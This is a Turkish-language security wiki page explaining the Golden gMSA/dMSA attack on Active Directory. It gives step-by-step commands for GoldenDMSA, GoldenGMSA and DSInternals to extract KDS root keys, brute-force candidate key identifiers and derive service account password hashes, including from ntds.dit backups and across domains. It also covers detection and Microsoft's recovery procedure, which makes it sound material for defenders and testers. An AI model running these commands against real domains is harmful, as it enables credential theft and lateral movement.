# <span class="translation-source-anchor" id="golden-gmsadmsa-attack-offline-derivation-of-managed-service-account-passwords"></span>Altın gMSA/dMSA Saldırısı (Yönetilen Hizmet Hesabı Parolalarının Çevrimdışı Türetilmesi)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Windows Yönetilen Hizmet Hesapları, bir yöneticinin uzun süre kullanılan bir parolayı yönetmesine gerek kalmadan hizmetleri çalıştırmak üzere tasarlanmış etki alanı sorumlularıdır:

1. **gMSA** (grup Yönetilen Hizmet Hesabı), `msDS-GroupMSAMembership` / `PrincipalsAllowedToRetrieveManagedPassword` aracılığıyla yetkilendirilen bilgisayarlar tarafından kullanılabilir.
2. **dMSA** (temsilci Yönetilen Hizmet Hesabı), **Windows Server 2025** ile kullanıma sunulmuştur. Normal kimlik doğrulamayı yetkilendirilmiş makine kimliklerine bağlar ve bir geçiş iş akışı aracılığıyla eski bir hizmet hesabının yerini alabilir.

**Altın dMSA** 'yı **BadSuccessor** ile karıştırmayın. Altın dMSA, KDS kök anahtar malzemesinin ele geçirilmesini gerektirir ve yönetilen hesap anahtarlarını türetir; [BadSuccessor](badsuccessor-dmsa-migration-abuse.md) ise bunun yerine bir dMSA nesnesi ve geçiş öznitelikleri üzerindeki denetimi kötüye kullanır.

Bir DC, her gMSA için birbirinden bağımsız oluşturulmuş bir düz metin parola saklamaz. Hesap parolasını bir **KDS kök anahtarından**, zaman indeksli bir Grup Anahtarı Dağıtım Protokolü (GKDI) anahtarından ve hesap SID'sinden türetir. Kök anahtar nesneleri, `CN=Master Root Keys,CN=Group Key Distribution Service,CN=Services,CN=Configuration,...` altındaki `msKds-ProvRootKey` nesneleridir; hassas değer `msKds-RootKeyData`'dır. `msDS-ManagedPasswordId` **bir GUID değildir**: KDS kök anahtarı GUID'sini, GKDI `L0`/`L1`/`L2` dizinlerini ve etki alanı/orman meta verilerini içeren ikili bir anahtar tanımlayıcısıdır. DC, KDF'yi `GMSA PASSWORD` etiketiyle ve bağlam olarak ikili SID ile uygular, ardından yalnızca gMSA parolasını almaya yetkili sorumlulara bir `MSDS-MANAGEDPASSWORD_BLOB` sunar.<sup>[[2]](#references)</sup>

Bir dMSA'nın çalışma biçimi normalde farklıdır: gizli bilgisinin DC'de kalması amaçlanır ve KDC, yetkili bir makineye kimlik bilgileri verir. Ancak dMSA'lar, altta yatan KDS/GKDI parola türetme mekanizmasını yeniden kullanır. Altın dMSA bu gizli bilgiyi doğrudan yeniden oluşturur ve böylece hizmet ana bilgisayarındaki amaçlanan makineye bağlı akışı ve Credential Guard'ı atlatır.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="golden-gmsa--golden-dmsa-attack"></span>Altın gMSA / Altın dMSA Saldırısı

Bir saldırgan, bir KDS kök anahtarını çıkardıktan sonra `msDS-ManagedPassword`'u okumadan bu anahtara bağlı hesapların parolalarını türetebilir. Bu, hesap başına parola alma ACL'sini atlatır ve ele geçirilen kök anahtar kullanımda kaldığı sürece olağan yönetilen parola döndürme işlemlerinden etkilenmez. gMSA'larda okunabilir `msDS-ManagedPasswordId` genellikle tam anahtar tanımlayıcısını sağlar. ACL ile kısıtlanmış dMSA'larda Altın dMSA, eksik tanımlayıcıyı yalnızca **1.024 adaya** indirger.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="prerequisites"></span>Ön koşullar

* İlgili KDS kök anahtarı nesnesi; genellikle Kurumsal Yönetici / orman kökü Etki Alanı Yöneticisi haklarıyla, yazılabilir bir DC'de `SYSTEM` olarak ya da açığa çıkmış yazılabilir bir DC veritabanından veya yedeğinden elde edilir.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>
* Hedef hesabın SID'si, DNS etki alanı, orman adı ve `sAMAccountName`.<sup>[[1]](#references)[[2]](#references)</sup>
* Doğrudan gMSA hesaplaması için base64 kodlu `msDS-ManagedPasswordId`; Altın dMSA için bunun yerine tahmin yürütülebilir.<sup>[[1]](#references)[[2]](#references)</sup>
* [`GoldenDMSA`](https://github.com/Semperis/GoldenDMSA) için .NET Framework 4.7.2 yüklü x64 Windows ana bilgisayarı.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="phase-1---extract-the-kds-root-key"></span>Aşama 1 - KDS kök anahtarını çıkarma

`GoldenDMSA` ve [`GoldenGMSA`](https://github.com/Semperis/GoldenGMSA), kök anahtar nesnesinin alanlarını base64 blob olarak dışa aktarır. Etki alanı bağımsız değişkeni olmadan araçlar orman kökünü sorgular ve uygun ayrıcalıklı dizin erişimi gerektirir.<sup>[[1]](#references)[[2]](#references)</sup> Etki alanı/orman bağımsız değişkeniyle yazılabilir bir DC üzerindeki `SYSTEM`, o DC'nin yerel Configuration adlandırma bağlamı çoğaltmasını sorgulayabilir.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

```cmd
:: GoldenDMSA: Enterprise Admin, or SYSTEM on a writable DC with --domain
GoldendMSA.exe kds
GoldendMSA.exe kds -g KDS_ROOT_KEY_GUID
GoldendMSA.exe kds --domain child.example.local

:: GoldenGMSA equivalents
GoldenGMSA.exe kdsinfo
GoldenGMSA.exe kdsinfo --guid KDS_ROOT_KEY_GUID
```

Hem kök anahtarın GUID'sini hem de base64 kök anahtar blob'unu kaydedin. Bir kayıt defteri `SECURITY`/`SYSTEM` kovanı dışa aktarımı tek başına KDS kök anahtarı değildir: yetkili materyal AD Configuration bölümündedir.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="phase-2---enumerate-gmsa--dmsa-objects"></span>Aşama 2 - gMSA / dMSA nesnelerini listeleme

gMSA'lar için `sAMAccountName`, `objectSid` ve ikili `msDS-ManagedPasswordId` değerini alın. Çağıranın `msDS-ManagedPassword` değerini almaya yetkisi olmasa bile, bu son değer normalde okunabilir.<sup>[[2]](#references)</sup>

```powershell
Get-ADServiceAccount -Filter * -Properties objectSid,msDS-ManagedPasswordId |
    Select-Object sAMAccountName,objectSid,msDS-ManagedPasswordId

GoldenGMSA.exe gmsainfo --domain example.local
```

Bir dMSA'nın varsayılan ACL'si, düşük ayrıcalıklı LDAP listelemesini engelleyebilir. `GoldenDMSA info`, LDAP'ı sorgulayabilir veya aday RID'leri listeleyip `\PIPE\lsarpc` üzerinden `LsaLookupSids` ile SID'leri çözümleyebilir; ardından dMSA'ları bilgisayar hesaplarından ve gMSA'lardan ayırt edebilir.<sup>[[1]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe info -d example.local -m ldap
GoldendMSA.exe info -d example.local -m brute -u alice -p PASSWORD -o EXAMPLE -r 5000
```

### <span class="translation-source-anchor" id="phase-3---reconstruct-or-guess-msds-managedpasswordid"></span>Aşama 3 - `msDS-ManagedPasswordId` değerini yeniden oluşturma veya tahmin etme

Anahtar tanımlayıcısı, bir hesap oluşturma zaman damgasının ardından gelen rastgele bitleri değil, `L0Index`, `L1Index` ve `L2Index` değerlerini içerir. Semperis, parola oluşturma yolunun aday `L0Index` değerini kullanmadığını, `L1Index` ve `L2Index` değerlerinin ise her birinin `0..31` aralığındaki değerlerle sınırlı olduğunu buldu. Sonuç olarak, kök anahtar GUID'sini, etki alanını, ormanı ve SID'yi bilen bir saldırgan tüm `32 * 32 = 1,024` aday tanımlayıcıyı oluşturabilir.<sup>[[1]](#references)</sup>

```cmd
:: Write 1,024 base64 ManagedPasswordId candidates to KDS_ROOT_KEY_GUID.txt
GoldendMSA.exe wordlist -s DMSA_SID -d example.local -f example.local -k KDS_ROOT_KEY_GUID

:: Derive and validate candidates; -t caches the successful TGT
GoldendMSA.exe bruteforce -s DMSA_SID -i KDS_ROOT_KEY_GUID -k KDS_ROOT_KEY_BASE64 -d example.local -u svc_dmsa$ -t
```

Türetme işlemleri çevrimdışı yapılır, ancak geçerli adayı belirlemek için genellikle kimlik doğrulama denemeleri gerekir. Bu, doğru anahtar bulunmadan önce çok sayıda başarısız Kerberos ön kimlik doğrulama veya NTLM doğrulama denemesine yol açabilir. AES Kerberos anahtarları için aracın kullandığı yönetilen hesap tuzu, `UPPERCASE.DNS.DOMAIN` + `host` + sondaki `$` olmadan küçük harfli hesap UPN'sidir (örneğin, `EXAMPLE.LOCALhostsvc_dmsa.example.local`).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="phase-4---compute-and-use-the-password"></span>Aşama 4 - Parolayı hesaplama ve kullanma

Tam tanımlayıcı biliniyorsa 256 baytlık parola arabelleğini hesaplayın ve NTLM/AES materyaline dönüştürün. Bu araçların yazdırdığı base64 değeri, kodlanmış parola arabelleğidir; LDAP `MSDS-MANAGEDPASSWORD_BLOB` değerinin kendisi **değildir** .<sup>[[2]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe compute -s ACCOUNT_SID -k KDS_ROOT_KEY_BASE64 -d example.local -m MANAGED_PASSWORD_ID_BASE64
GoldendMSA.exe convert -d example.local -u svc_account$ -p BASE64_PASSWORD

GoldenGMSA.exe compute --sid ACCOUNT_SID --kdskey KDS_ROOT_KEY_BASE64 --pwdid MANAGED_PASSWORD_ID_BASE64
```

NTLM sonucu, NTLM kabul edilen yerlerde kullanılabilir; AES anahtarı ise yönetilen hesabın yalnızca AES kullandığı durumlarda hash üzerinden geçiş / TGT istekleri için kullanılabilir. Bu, saldırganın makinesini `PrincipalsAllowedToRetrieveManagedPassword` listesine eklemeden, ele geçirilmiş yönetilen hizmet hesabının ayrıcalıklarını, SPN'lerini, yetkilendirme yapılandırmasını ve kaynak erişimini sağlar.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="offline-derivation-from-a-dc-database-backup"></span>DC veritabanı yedeğinden çevrimdışı türetme

Veritabanı edinimi hakkında bilgi için [Windows kimlik bilgilerini çalma](../stealing-credentials/) sayfasına bakın.

Zaten **yazılabilir** bir DC'den alınmış bir `ntds.dit` kopyanız varsa, DSInternals `Get-ADDBServiceAccount` gMSA/dMSA nesnelerini ve KDS kök anahtarlarını bu kopyadan okur ve yönetilen hesapların NT karma değerini ve Kerberos anahtarlarını türetir LDAP sorguları veya çevrimiçi dMSA aday doğrulama döngüsü olmadan.<sup>[[6]](#references)[[7]](#references)</sup> Bu girdiler veritabanında şifrelenmediğinden `SYSTEM` kovanına veya BootKey'e gerek yoktur.<sup>[[7]](#references)</sup>

```powershell
Import-Module DSInternals
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit'
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit' -EffectiveTime (Get-Date).AddMonths(1)
```

`-EffectiveTime`, türetilecek anahtar döngüsünü seçer; bu nedenle daha eski bir yedek bile, hâlâ kullanımda olan hesabı ve KDS kök anahtarını **içeriyorsa** güncel veya gelecekteki bir anahtar üretebilir.<sup>[[6]](#references)[[7]](#references)</sup> Bu, bir RODC yedeği üzerinden izlenecek bir yol değildir: `msKds-RootKeyData`, RODC filtrelenmiş öznitelik kümesindedir ve cmdlet RODC veritabanlarını desteklemez.<sup>[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-configuration-partition-abuse"></span>Etki Alanları Arası Configuration Bölümü İstismarı

KDS kök anahtar nesneleri, ormanın Configuration adlandırma bağlamında bulunur.<sup>[[5]](#references)</sup> Anahtar materyalleri alt etki alanlarındaki yazılabilir DC'lere ulaşır, ancak `msKds-RootKeyData` RODC'lerden filtrelenir.<sup>[[5]](#references)[[6]](#references)</sup> Sonuç olarak, yazılabilir bir alt etki alanı DC'sindeki `SYSTEM`, yerel çoğaltmadaki orman kökü KDS materyalini okuyabilir; alt etki alanı yöneticileri nesneyi doğrudan orman kökü DC'sinden okuyamasa da.<sup>[[5]](#references)</sup> Saldırgan bir üst etki alanı gMSA'sının `msDS-ManagedPasswordId` değerini de okuyabiliyorsa, GoldenGMSA bu üst etki alanı hesabının parolasını hesaplayabilir; SID filtrelemesi bu kriptografik saldırıyı engellemez.<sup>[[5]](#references)</sup>

```cmd
:: Run as SYSTEM on a writable child.example.local DC
GoldenGMSA.exe kdsinfo --forest child.example.local

:: Query target metadata in the parent, then combine both inputs
GoldenGMSA.exe gmsainfo --domain example.local
GoldenGMSA.exe compute --sid PARENT_GMSA_SID --domain example.local --forest child.example.local
```

## <span class="translation-source-anchor" id="detection-containment-and-recovery"></span>Tespit, Önleme ve Kurtarma

* **Master Root Keys** kapsayıcısında, `msKds-ProvRootKey` nesneleri tarafından devralınan ve `msKds-RootKeyData` için başarılı okuma işlemlerini izleyen bir SACL yapılandırın. Directory Service Access denetimi etkinleştirildiğinde, çevrimiçi bir çıkarma Güvenlik olayı **4662** oluşturur; beklenen DC'ler veya Tier-0 operatörleri dışında kalan özneleri araştırın. Ayrıca bu SACL'lerdeki ve kök anahtar nesnesi ACL'lerindeki değişiklikleri denetleyin.<sup>[[1]](#references)[[2]](#references)[[4]](#references)</sup>
* Alt etki alanından üst etki alanına yönelik bir saldırıda KDS nesnesi, ele geçirilmiş alt etki alanı DC'sinin yerel çoğaltmasından okunur; bu nedenle orman kökü etki alanı bu okumayı gözlemleyemeyebilir. Üst etki alanında, `msDS-GroupManagedServiceAccount` nesnelerindeki `msDS-ManagedPasswordId` değerinin (şema GUID'si `0e78295a-c6d3-0a40-b491-d62251ffa0a6`) başarılı okumalarını denetleyin ve başka bir etki alanındaki sorumluların yaptığı okumaları araştırın.<sup>[[5]](#references)</sup>
* KDS nesnesine erişimi, yönetilen hesaplarla gerçekleştirilen olağandışı oturum açma işlemleriyle ve `$` ile biten hizmet hesaplarında görülen Kerberos/NTLM başarısızlıklarındaki artışlarla ilişkilendirin. Önceden veritabanı veya yedek hırsızlığı gerçekleşmişse çevrimdışı hesaplama, çalışan bir DC tarafından görünmez.<sup>[[1]](#references)[[3]](#references)</sup>
* Kök anahtar açığa çıktıktan sonra sıradan parola döndürme yeterli değildir. Microsoft'un güncel kurtarma prosedürü yeni bir KDS kök anahtarı oluşturur, ilgili tüm DC'lerde KDS'yi yeniden başlatır ve etkilenen hesapları bu anahtara geçirir. Maruziyetin kapsamı veya zamanı bilinmiyorsa ve güvenli bir döndürme sürecini beklemek kabul edilemezse, ele geçirilen anahtarı kullanmış tüm gMSA'ları değiştirin; kapsam biliniyorsa Microsoft, güvenli döndürmeyi zorlamak için yetkili geri yükleme iş akışını belgeliyor. Eski anahtarı silmeden önce `msDS-ManagedPasswordId` içindeki yeni anahtar GUID'sini doğrulayın.<sup>[[4]](#references)</sup>
* DC veritabanı ve yedeklerine erişimi, Configuration bölümü çoğaltmasını ve KDS kök anahtarı yönetimini Tier-0 olarak değerlendirin. `ManagedPasswordIntervalInDays` değerini düşürmek bazı kurtarma sürelerini kısaltır, ancak ele geçirilmiş bir kök anahtarı geçersiz kılmaz.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="tooling"></span>Araçlar

* [`DSInternals`](https://github.com/MichaelGrafnetter/DSInternals) - yazılabilir bir DC veritabanı yedeğinden çevrimdışı yönetilen hesap anahtarı türetme.<sup>[[7]](#references)</sup>
* [`Semperis/GoldenDMSA`](https://github.com/Semperis/GoldenDMSA) - dMSA/gMSA numaralandırma, tanımlayıcı oluşturma, 1.024 aday doğrulama, parola hesaplama ve NTLM/AES dönüştürme.<sup>[[3]](#references)</sup>
* [`Semperis/GoldenGMSA`](https://github.com/Semperis/GoldenGMSA/) - gMSA/KDS numaralandırma ve çevrimiçi, çevrimdışı ve etki alanları arası parola hesaplama.<sup>[[2]](#references)</sup>
* [`Rubeus`](https://github.com/GhostPack/Rubeus) ve [`Impacket`](https://github.com/fortra/impacket) - yetkili testlerde türetilmiş NTLM/AES anahtarlarını kullanma veya doğrulama.



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Golden dMSA - Yetkilendirilmiş Yönetilen Hizmet Hesapları için kimlik doğrulama atlatma](https://www.semperis.com/blog/golden-dmsa-what-is-dmsa-authentication-bypass/)
- [2] [gMSA Active Directory Saldırıları](https://www.semperis.com/blog/golden-gmsa-attack/)
- [3] [Semperis/GoldenDMSA GitHub deposu](https://github.com/Semperis/GoldenDMSA)
- [4] [Microsoft - Golden gMSA saldırısından nasıl kurtarılır](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/recover-from-golden-gmsa-attack)
- [5] [Etki alanları arasında güvenlik sınırı olarak SID filtresi mi? Bölüm 5 - Golden gMSA güven ilişkisi saldırısı](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [6] [SpecterOps - ntds.dit dosyalarından son damlasına kadar verim alma](https://specterops.io/blog/2025/08/14/juicing-ntds-dit-files-last-drop-dsinternals-powershell-active-directory-offline-attacks/)
- [7] [DSInternals - Get-ADDBServiceAccount belgeleri](https://github.com/MichaelGrafnetter/DSInternals/blob/master/Documentation/PowerShell/Get-ADDBServiceAccount.md)
{{#include ../../banners/hacktricks-training.md}}
